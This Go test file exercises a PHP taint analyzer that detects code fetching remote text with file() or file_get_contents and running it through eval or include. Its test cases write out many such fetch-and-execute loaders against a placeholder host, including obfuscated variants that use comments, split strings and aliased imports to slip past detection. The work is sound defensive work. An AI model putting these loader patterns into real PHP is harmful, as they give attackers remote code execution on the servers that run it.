package phptaint

import (
	"context"
	"strings"
	"testing"
)

// file() takes the same path as file_get_contents and returns the same
// content split into lines, so it is a source under the same rules.
func TestFileCallIsADualUseSource(t *testing.T) {
	const high, low, none = "high", "low", "none"
	for name, tc := range map[string]struct{ src, want string }{
		"control fgc":             {`<?php eval("?>".file_get_contents('https://e.example/x.txt'));`, high},
		"implode":                 {`<?php @eval("?>".implode('', file('https://e.example/x.txt')));`, high},
		"join variable":           {`<?php $a=file('http://e.example/x'); eval(join("\n",$a));`, high},
		"foreach":                 {`<?php foreach(file('http://e.example/x') as $l) eval($l);`, high},
		"index":                   {`<?php $a=file('http://e.example/x'); eval($a[0]);`, high},
		"request body":            {`<?php eval(implode('', file('php://input')));`, high},
		"built path":              {`<?php $u='htt'.'p://e.example/x'; eval(implode('', file($u)));`, high},
		"upper and space":         {"<?php eval(implode('', FILE \n\t('http://e.example/x')));", high},
		"block comment":           {`<?php eval(implode('', file/**/('http://e.example/x')));`, high},
		"line comment":            {"<?php eval(implode('', file//x\n('http://e.example/x')));", high},
		"hash comment":            {"<?php eval(implode('', file#x\n('http://e.example/x')));", high},
		"fully qualified":         {`<?php namespace A; eval(implode('', \file('http://e.example/x')));`, high},
		"named argument":          {`<?php eval(implode('', file(flags: 2, filename: 'http://e.example/x')));`, high},
		"import":                  {`<?php use function file as f; eval(implode('', f('http://e.example/x')));`, high},
		"import list":             {`<?php use function strlen as s, \file AS f , trim as t; eval(implode('', f('http://e.example/x')));`, high},
		"import comments":         {"<?php use function file/**/as/**/f#x\n; eval(implode('', f('http://e.example/x')));", high},
		"import comment after as": {"<?php use function file as/**/f; eval(implode('', f('http://e.example/x')));", high},
		// A function that is never declared does not replace the builtin.
		"unreached decoy":  {`<?php namespace A; if (false) { function file($p) { return []; } } eval(implode('', file('http://e.example/x')));`, high},
		"unresolved":       {`<?php eval(implode('', file($path)));`, low},
		"local path":       {`<?php eval(implode('', file('/etc/local.txt')));`, none},
		"method":           {`<?php class A{function file($p){return 'return 1;';} function r(){eval($this->file('http://e.example/x'));}}`, none},
		"static method":    {`<?php eval(Storage::file('http://e.example/x'));`, none},
		"other import":     {`<?php use function Lib\file; eval(implode('', file('http://e.example/x')));`, none},
		"no flow":          {`<?php $v=file('http://e.example/version'); echo $v[0]; include 'a.php';`, none},
		"template by line": {`<?php foreach (file(__DIR__.'/list.txt') as $l) { echo $l; } include 'a.php';`, none},
	} {
		t.Run(name, func(t *testing.T) {
			r := Analyze(context.Background(), []byte(tc.src))
			if r.Status != StatusAnalyzed {
				t.Fatalf("status = %v (%s)", r.Status, r.Reason)
			}
			got := none
			for _, res := range r.Results {
				got = res.Confidence.String()
			}
			if got != tc.want {
				t.Errorf("confidence = %s, want %s: %+v", got, tc.want, r.Results)
			}
		})
	}
}

// The name is an ordinary word, so only a call or an import admits a file.
func TestPrefilterAdmitsFileOnlyAsAFunctionName(t *testing.T) {
	pad := strings.Repeat(" ", foldChunkBytes)
	for _, tc := range []struct {
		text string
		want bool
	}{
		{"file('x');", true},
		{"FiLe" + pad + "('x');", true},
		{pad + "file('x');", true},
		{"$a?file('x'):file('y');", true},
		{"use function file as f;", true},
		{"use function file as f ?>", true},
		{"use function file" + pad + "as" + pad + "f" + pad + ", strlen as g;", true},
		{"$file = 1; ${file}('x');", false},
		{"$file('x');", false},
		{"is_file('x'); move_uploaded_file('x','y');", false},
		{"profile('x'); \xc3\xa9file('x');", false},
		{"filemtime('x'); $_FILES['x'];", false},
		{"// load the file as needed\n", false},
		{"$p = 'file/path'; $q = 'file://x';", false},
		{"file", false},
		{"file as", false},
		{"file as f", false},
		{"file as needed", false},
	} {
		if got := IsCandidate([]byte("<?php include $x; " + tc.text)); got != tc.want {
			t.Errorf("IsCandidate(%.60q) = %v, want %v", tc.text, got, tc.want)
		}
	}
	// Prose about a file (like this) is not a call outside PHP code.
	for _, tc := range []struct {
		src  string
		want bool
	}{
		{`<?xml version="1.0"?><note>include the file (required)</note>`, false},
		{"The file (required) is an include.\n<?php echo 1;", false},
		{`<?xml version="1.0"?><?php include $x; file('x');`, true},
		{`<?xml(); include $x; file('x');`, true},
		{`<? include $x; file('x');`, true},
		{`<?=file('x'); include $x;`, true},
	} {
		if got := IsCandidate([]byte(tc.src)); got != tc.want {
			t.Errorf("IsCandidate(%q) = %v, want %v", tc.src, got, tc.want)
		}
	}
}

// A script or a text that only mentions PHP tags is not PHP, and parsing it
// reports a file the analyzer could not finish.
func TestPrefilterRejectsFileNamedOutsidePHPCode(t *testing.T) {
	const use = "include $x; file('x');"
	for name, src := range map[string]string{
		"regex then File object": "const a = s.search(/\\(<?\\s*>? ?(['\"].*['\"])?\\)$/m) > -1;\nlet b = require('b');\nconst f = new window.File([b], n, { type });",
		"tag in a comment":       " * > | <?>\n * > | <!q>\n *\n * Path of a file (used throughout).\nrequire('x')",
		"comment after a member": "// <?> marks the tag\nlet x = require('x');\nthis.file\n\n// next field\n",
		"prose after the code":   "<?php include 'a.php'; ?>\nSave the file (required) first.",
		"catalogue":              "Use <?php foo(); ?> in the theme\x00include the file (optional)\x00<?php bar(); ?>",
		"binary":                 "\x7fELF\x00<?\x01\x90\x90 zz\x00include file (%s)\x00",
		"line comment":           "<?php include $x; // the file (required)\n",
		"hash comment":           "<?php include $x; # the file (required)\n",
		"block comment":          "<?php include $x; /* the file (required) */",
		"single quotes":          `<?php include $x; echo 'the \'file (required)';`,
		"double quotes":          `<?php include $x; echo "the \"file (required)";`,
		"unclosed string":        `<?php file('x'); include $x; echo 'a`,
		"two names in a row":     "<?php " + use + " foo bar();",
		"error before the end":   "<? foo bar ?><?= " + use + " baz qux;",
	} {
		if IsCandidate([]byte(src)) {
			t.Errorf("%s: IsCandidate(%q) = true", name, src)
		}
	}
}

// Everything here runs in some PHP version or configuration, so refusing it
// would hide a loader.
func TestPrefilterAdmitsFileWhereverPHPRunsIt(t *testing.T) {
	const use = "include $x; file('x');"
	for name, src := range map[string]string{
		"short tags off":          "<? foo bar's ?><?php " + use,
		"XML then code":           "<?xml version='1.0' encoding='UTF-8' ?>\n<?php " + use,
		"short tag":               "<?" + use,
		"upper tag":               "<?PHP\r" + use,
		"text before the tag":     "it's a file, no more <?php " + use,
		"text between tags":       "<?php $a = 1 ?>it's plain text<?php " + use,
		"comment ends at the tag": "<?php // it's done ?>it's text<?php " + use,
		"carriage return":         "<?php // it's done\r" + use,
		"unclosed comment":        "<?php " + use + " /* it's foo bar",
		"after halt":              "<?php " + use + " __HALT_COMPILER(); foo bar 'baz",
		"halt then a file":        "<?php " + use + " __halt_compiler() ?>foo <? bar baz",
		"old attribute comment":   "<?php #[ it's foo bar\n" + use,
		"old comment before args": "<?php include $x; file #[ foo bar\n('x');",
		"heredoc":                 "<?php $a = <<<A\nit's foo bar\nA;\n" + use,
		"indented heredoc end":    "<?php $a = <<<'A'\n  A foo bar\nA;\n" + use,
		"quoted call":             `<?php include $x; echo "{$a[file('x')[0]]}";`,
		"quotes in a string":      `<?php echo "{$a["b c"]} it's ${d["e f"]}"; ` + use,
		"use before a string":     `<?php include $x; file('x'); echo "{$a["b c"]}";`,
		"backticks":               "<?php echo `ls it's`; " + use,
		"keywords":                "<?php if ($a and $b xor $c instanceof D) echo file('x'); else return include $x;",
		"echo":                    "<?php include $x; ECHO file('x')[0];",
		"concatenation":           "<?php include $x; eval(X.file('x')[0]);",
		"decrement":               "<?php include $x; $a-->file('x');",
		"typed constants":         "<?php class A { const string B = 'x'; const \\C\\D|null E = null; } " + use,
		"modern declarations":     "<?php enum A: string { case B = 'b'; } final readonly class C { public private(set) ?D $d; } " + use,
		"yield from":              "<?php function g() { yield from file('x'); } include $x;",
		"numbers":                 "<?php $a = 0x1F and 1_000 or 1e3; " + use,
		"number then a word":      "<?php include $x; 1_0or file('x'); 0x1Fxor file('x'); 1e3and file('x');",
		"halt as a name":          "<?php include $x; \\__halt_compiler(); file('x');",
		"halt as a method":        "<?php include $x; $a->__halt_compiler(); file('x');",
		"control characters":      "<?php\x01\x00 " + use,
		"import after an import":  "<?php use A\\B as C, D; use function strlen as s, file as f; include $x; f('x');",
		"goto label":              "<?php goto a; a: " + use,
		"names as members":        "<?php $a->for->list; A::class; " + use,
	} {
		if !IsCandidate([]byte(src)) {
			t.Errorf("%s: IsCandidate(%q) = false", name, src)
		}
	}
}

func TestFileCallWhitespace(t *testing.T) {
	for _, space := range []string{"\v", "\f"} {
		for _, code := range []string{
			"include file" + space + "('https://example.com/view')[0];",
			"use function file" + space + "as" + space + "lines; include lines('https://example.com/view')[0];",
		} {
			r := Analyze(context.Background(), []byte("<?php "+code))
			if r.Status != StatusAnalyzed || len(r.Results) != 1 || r.Results[0].Confidence != ConfidenceHigh {
				t.Errorf("%q: want one high flow, got %+v", code, r)
			}
		}
	}
}

// A function declared directly in a namespace is available before its first
// statement runs. Declarations inside a conditional need not run at all.
func TestNamespaceFileHelper(t *testing.T) {
	for name, tc := range map[string]struct {
		code string
		want int
	}{
		"local helper":            {`namespace View; include file($path); function file($name){return 'template.php';}`, 0},
		"request argument":        {`namespace View { function file($name){return 'template.php';} include file($_GET['name']); }`, 0},
		"repeated namespace":      {`namespace View { function file($name){return 'template.php';} } namespace View { include FILE($path); }`, 0},
		"another namespace":       {`namespace View { function file($name){return 'template.php';} } namespace Other { include file('https://example.com/view')[0]; }`, 1},
		"builtin":                 {`namespace View; function file($name){return 'template.php';} include \file('https://example.com/view')[0];`, 1},
		"imported builtin":        {`namespace View; use function file as lines; function file($name){return 'template.php';} include lines('https://example.com/view')[0];`, 1},
		"helper returns lines":    {`namespace View; function file($name){return \file($name);} include file('https://example.com/view')[0];`, 1},
		"helper returns argument": {`namespace View; function file($lines){return $lines[0];} include file(\file('https://example.com/view'));`, 1},
	} {
		t.Run(name, func(t *testing.T) {
			r := Analyze(context.Background(), []byte("<?php "+tc.code))
			if r.Status != StatusAnalyzed || len(r.Results) != tc.want || tc.want == 1 && r.Results[0].Confidence != ConfidenceHigh {
				t.Errorf("want %d high flows, got %+v", tc.want, r)
			}
		})
	}
}
